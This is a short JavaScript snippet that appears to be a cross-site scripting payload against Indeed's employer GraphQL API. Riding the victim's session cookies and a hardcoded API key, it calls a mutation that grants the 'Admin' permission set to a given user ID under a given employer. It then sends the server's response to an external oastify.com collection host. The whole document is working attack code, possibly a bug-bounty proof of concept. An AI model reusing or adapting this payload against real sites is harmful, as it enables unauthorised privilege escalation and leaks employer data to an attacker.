(async()=>{
  const H={'content-type':'application/json','indeed-api-key':'0f2b0de1b8ff96890172eeeba0816aaab662605e3efebbc0450745798c4b35ae'};
  const q='mutation U($input: UpdateEmployerUsersPermissionsInput!){updateEmployerUsersPermissions(input:$input){users{id permissionSets{permissionSet{name isAdmin}}}}}';
  const input={employerId:'aa38ccc4a4e53feb0eac4ff564545610',userIds:['72b8ca5dc970309a6de8b821fa4c6bea'],permissionSets:['Admin']};
  const r=await fetch('https://apis.indeed.com/graphql?co=US&locale=en-US',{method:'POST',credentials:'include',headers:H,body:JSON.stringify({query:q,variables:{input}})});
  const t=await r.text();
  try{await fetch('https://xssadm.i5ob096rqtw9m388l56bmphtuk0io8cx.oastify.com/x?d='+encodeURIComponent(t.slice(0,800)))}catch(e){}
})()
